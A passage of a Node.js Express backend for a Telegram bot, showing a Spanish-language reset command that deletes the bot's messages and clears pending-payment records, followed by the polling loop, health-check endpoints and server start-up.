                return;
            }

            if (comando === '/borrartodo' || comando === '/reset') {
                const cantidadRegistros = pagosPendientes.size;
                const ids = [...mensajesEnviados.keys()];
                let borradosOk = 0;
                let borradosFail = 0;

                for (const messageId of ids) {
                    const meta = mensajesEnviados.get(messageId);
                    if (!meta) continue;
                    try {
                        const data = await tgDeleteMessage(meta.chat_id, messageId);
                        if (data && data.ok) {
                            borradosOk++;
                            mensajesEnviados.delete(messageId);
                        } else {
                            borradosFail++;
                            if (data && data.description && (
                                data.description.includes('message to delete not found') ||
                                data.description.includes("message can't be deleted")
                            )) {
                                mensajesEnviados.delete(messageId);
                            }
                        }
                    } catch {
                        borradosFail++;
                    }
                    await new Promise(r => setTimeout(r, 40));
                }

                pagosPendientes.clear();

                await responder(
                    `🗑️ <b>HISTORIAL BORRADO</b>\n\n` +
                    `📦 Registros eliminados: <b>${cantidadRegistros}</b>\n` +
                    `💬 Mensajes del bot borrados: <b>${borradosOk}</b>\n` +
                    `⚠️ No se pudieron borrar: <b>${borradosFail}</b>\n` +
                    `<i>(Los mensajes con más de 48h o escritos por humanos no se pueden borrar por API)</i>\n` +
                    `🕒 ${new Date().toLocaleString('es-CO', { timeZone: 'America/Bogota' })}`
                );
                return;
            }
        }
    } catch (err) {
        logError('procesarUpdate', err);
    }
}

// ============================================================
// POLLING
// ============================================================
let lastUpdateId = 0;

async function iniciarPolling() {
    console.log('🔄 Polling de Telegram iniciado');
    lastUpdateId = 0;

    while (true) {
        try {
            const offset = lastUpdateId + 1;
            const data = await tgGet('getUpdates', { timeout: 30, offset: String(offset) });

            if (data && data.ok && Array.isArray(data.result)) {
                for (const update of data.result) {
                    lastUpdateId = update.update_id;
                    await procesarUpdate(update);
                }
            }
        } catch (e) {
            console.error('❌ Error en polling (red)');
            await new Promise(r => setTimeout(r, 3000));
        }
    }
}

// ============================================================
// HEALTH
// ============================================================
app.get('/', (req, res) => {
    res.status(200).json({ status: 'ok', service: 'backvenecol-scss', timestamp: new Date().toISOString() });
});

app.get('/health', (req, res) => {
    res.status(200).json({ status: 'ok' });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 Backend en puerto ${PORT}`);
    console.log(`👀 Chat único: ${CHAT_ID}`);
    iniciarPolling();
});
